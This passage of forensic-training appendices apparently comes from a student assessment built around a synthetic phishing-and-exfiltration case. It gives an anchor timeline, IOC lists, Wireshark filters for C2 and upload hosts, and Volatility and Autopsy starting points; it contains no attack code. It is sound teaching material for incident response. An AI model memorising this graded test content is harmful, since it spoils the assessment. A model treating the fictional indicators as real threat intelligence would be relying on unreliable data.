**Wireshark 4.2.2 — C2 endpoint filter**

![Wireshark C2 endpoint filter](../screenshots/Wireshark_C2_beacon_filter.png)

**Wireshark 4.2.2 — upload destination filter**

![Wireshark upload endpoint filter](../screenshots/Wireshark_upload_endpoint_filter.png)

**Autopsy 4.23.1 — native case open with the workstation image registered as a data source**

![Autopsy case open in GUI](../screenshots/Autopsy_case_open_in_gui.png)

## Appendix D. Forensic Timeline Master Reference

~~~text
Appendix D - Forensic Timeline Master Reference
Case ID: SMR-FOR26-0917 | Incident date: 17 Sep 2026
Purpose: Provide high-confidence anchor points for chronology. This is NOT a complete incident timeline and should not replace student correlation.

TIME NORMALISATION
- Network/Proxy/DNS/DLP log: UTC (Z)
- Memory/EDR endpoint times: BST (UTC+1)
- Incident-response log: BST (UTC+1)
- Email Date header: BST (+0100); mail-gateway Received stamps: UTC (+0000)
- When building a master timeline, normalise all entries to one timezone and retain the original source time where useful.

Normalised UTC | Source | High-confidence anchor | Evidence reference
07:44:58 | MAIL-GW1 | Supplier-themed message delivered to L. Patel | Task3_Phish_Alert.eml / Task3_Network_Log.txt
07:47:52 | Endpoint/EDR | HTML attachment opened; Edge launched from Outlook context | Task3_Network_Log.txt / Task3_MemoryDump_Notes.txt
07:48:03 | Proxy | First TLS connection to secure-greengrid.example | Task3_Network_Log.txt
07:49:11 | Proxy | Tender_Clarification_Viewer.zip downloaded | Task3_Network_Log.txt
07:50:22 | Endpoint/EDR | Hidden encoded PowerShell process started | Task3_MemoryDump_Notes.txt
07:50:39 | DNS | telemetry-sync.example resolved to 203.0.113.44 | Task3_Network_Log.txt
07:51:04 | Firewall | First selected short TLS flow to 203.0.113.44 | Task3_Network_Log.txt
07:54:11 | Endpoint/EDR | TelemetrySync scheduled task created (08:54:11 BST source time) | Task3_MemoryDump_Notes.txt
07:55:18 | File audit | First selected confidential project file read | Task3_Network_Log.txt
08:09:12 | Endpoint/EDR | 7z.exe started archive creation | Task3_Network_Log.txt / Task3_MemoryDump_Notes.txt
08:11:33 | Endpoint/EDR | SMR_Tender_2026-09-17.zip created (48,371,944 bytes) | Task3_Network_Log.txt / Task3_MemoryDump_Notes.txt
08:13:17 | Firewall | First large TLS upload segment to 192.0.2.145 | Task3_Network_Log.txt
08:17:02 | Proxy | First upload session reset after ~32.5 MB observed | Task3_Network_Log.txt
08:17:18 | Proxy | Second TLS session shows resume indicator | Task3_Network_Log.txt
08:19:09 | Proxy | Second session returns HTTP status 200; TLS content itself not inspected | Task3_Network_Log.txt
08:20:05 | DLP | High-severity alert with 48,649,688 observed outbound bytes | Task3_Network_Log.txt
08:31:02 | Network response | Wired switch port moved to quarantine VLAN (09:31:02 BST incident time) | Task4_Incident_Log_St Marys.txt
08:32:25 | Wi-Fi | WS-LPATEL renews corporate Wi-Fi lease despite wired quarantine | Task3_Network_Log.txt / Task4_Incident_Log_St Marys.txt
08:34:44 | DLP | Emergency rule blocks a further 2,097,152-byte cloud attempt | Task3_Network_Log.txt
08:38:17 | EDR response | Suspicious PowerShell process terminated before memory acquisition | Task4_Incident_Log_St Marys.txt
08:39:02 | EDR response | sync.ps1 quarantined before disk acquisition | Task4_Incident_Log_St Marys.txt
08:40:09 | EDR response | TelemetrySync scheduled task deleted by automated remediation | Task4_Incident_Log_St Marys.txt
08:47:30 | EDR response | Full network containment applied to all adapters | Task4_Incident_Log_St Marys.txt
09:02:14 | IR collection | Memory acquisition started | Task4_Incident_Log_St Marys.txt
09:05:51 | IR collection | Memory acquisition completed and later hash-verified | Task4_Incident_Log_St Marys.txt
09:28:11 | IR collection | Offline E01 imaging started through hardware write blocker | Task4_Incident_Log_St Marys.txt
10:41:22 | IR collection | E01 imaging completed; verification passed | Task4_Incident_Log_St Marys.txt

Correlation prompts
- Which events indicate initial access, execution, persistence, discovery/collection, staging, exfiltration and containment?
- Which anchor events support a conclusion directly, and which require interpretation of ambiguous telemetry?
- How does the wired/Wi-Fi distinction affect the assessment of containment effectiveness?
- Do not treat total network bytes as a guaranteed exact copy of the staged archive; explain protocol overhead, retries and visibility limitations.
~~~

## Appendix E. Analyst Summary Sheet

~~~text
APPENDIX E - ANALYST SUMMARY SHEET
Case: St Mary’s Renewables Ltd. (SMR-FOR26-0917)
Incident date: 17 Sep 2026
Focus host: WS-LPATEL
Primary user: L. Patel (lpatel@stmarysrenewables.co.uk)
Host interfaces observed: wired 10.24.16.57; Wi-Fi 10.24.17.57

PURPOSE
This sheet provides triage starting points and initial SOC-labelled indicators. It is not an answer key. Students must validate indicators against the supplied artefacts and distinguish malicious, benign and uncertain activity.

TIMEZONE QUICK REFERENCE
- Task3_Network_Log.txt = UTC (Z)
- Task3_MemoryDump_Notes.txt = BST (UTC+1)
- Task4_Incident_Log_St Marys.txt = BST (UTC+1)
- Task3_Phish_Alert.eml = mixed standard email headers; Date is +0100 and Received headers are +0000

INITIAL IOC / TRIAGE CANDIDATES
High-confidence starting points:
- secure-greengrid.example -> 198.51.100.77 (phishing/landing infrastructure)
- telemetry-sync.example -> 203.0.113.44 (repeated low-volume TLS sessions; investigate as possible C2)
- vaultshare-files.example -> 192.0.2.145 (unauthorised file-sharing/upload destination)
- 198.51.100.62 / 203.0.113.62 (mail relay/origin infrastructure associated with the delivered message)
- Tender_Clarification_17Sep.html (email attachment)
- Tender_Clarification_Viewer.zip / Tender_Clarification_Viewer.lnk (download/launch artefacts)
- C:\Users\lpatel\AppData\Roaming\sync.ps1
- \Microsoft\Windows\Update\TelemetrySync (scheduled task)
- C:\Users\lpatel\AppData\Local\Temp\SMR_Tender_2026-09-17.zip

Known-good / likely background candidates (validate rather than blindly exclude):
- sharepoint.corp.example -> 192.0.2.40
- teams-cdn.corp.example -> 192.0.2.30
- ocsp.vendor.example / updates.vendor.example -> 198.51.100.30-32
- portal.greengrid-energy.example -> 198.51.100.201 (established supplier portal; distinct from the suspicious lookalike infrastructure)
- OneDrive.exe startup entry under HKCU Run

Potential false-positive / unrelated item:
- LAB-ENG07 -> 198.51.100.199 rare-destination alert. Incident log records later validation against an approved engineering test service.

EMAIL TRIAGE
Check:
- From vs Return-Path alignment
- Received chain and originating IPs
- SPF/DKIM results versus DMARC outcome
- Reply-To domain
- Message-ID domain
- attachment name/hash and MIME encoding
- URL/domain embedded in the decoded HTML attachment
Do not assume SPF/DKIM pass means the displayed sender identity is trustworthy.

NETWORK TRIAGE / WIRESHARK-STYLE FILTER IDEAS
- ip.addr == 203.0.113.44
- ip.addr == 192.0.2.145
- tls.handshake.extensions_server_name contains "telemetry-sync.example"
- tls.handshake.extensions_server_name contains "vaultshare-files.example"
- dns.qry.name contains "greengrid"
- dns.qry.name == "telemetry-sync.example"
- ip.addr == 10.24.16.57 || ip.addr == 10.24.17.57
Questions to answer:
- Does the repeated traffic pattern support C2 beaconing?
- What changed when the wired interface was quarantined?
- What evidence supports or limits a claim of successful exfiltration?
- Which alerts/flows are unrelated or routine?

MEMORY / VOLATILITY3 STARTING POINTS
- windows.pslist / windows.pstree
- windows.cmdline
- windows.netscan
- windows.filescan
- windows.registry.hivelist / windows.registry.printkey
- windows.malfind (interpret heuristics cautiously)
Look for:
- terminated PowerShell evidence retained in EDR/cache strings
- encoded-command content and decoded script fragments
- archive staging path and file size/hash
- persistence artefacts and legitimate lookalikes
- browser/download evidence
- endpoints on both wired and Wi-Fi interfaces

AUTOPSY / SLEUTH KIT STARTING POINTS
Search or timeline around:
- 08:45-10:15 BST on 17 Sep 2026
- Tender_Clarification_Viewer
- sync.ps1
- TelemetrySync
- SMR_Tender_2026-09-17.zip
- NSAE_Tender_Pricing_v7.xlsx
- WTG_Cable_Route_RevC.dwg
- Risk_Register_Internal.xlsx
- Bid_Strategy_Notes.docx
- Supplier_Discount_Schedule.xlsx
Consider browser download history, RecentDocs, scheduled-task artefacts, temporary directories and file-system timestamps.

INCIDENT-RESPONSE EVALUATION PROMPTS
Assess not only whether an action was reasonable, but also its timing and evidential consequence:
- wired-only quarantine versus complete endpoint containment
- process termination before memory capture
- automated quarantine/deletion of suspected persistence before forensic acquisition
- session revocation and password reset
- emergency destination blocking and later narrowing of an over-broad rule
- acquisition sequencing: live volatile capture followed by offline imaging
- evidence register amendment rather than silent correction

CONFIDENCE / REPORTING NOTE
A strong answer should separate:
1. observed fact (e.g., byte counts, file size, process record),
2. interpretation (e.g., likely C2 or likely completed upload), and
3. limitation (e.g., encrypted payload, retries, protocol overhead, pre-capture remediation).

Training notice: All indicators are synthetic and reserved for this assessment dataset.
~~~
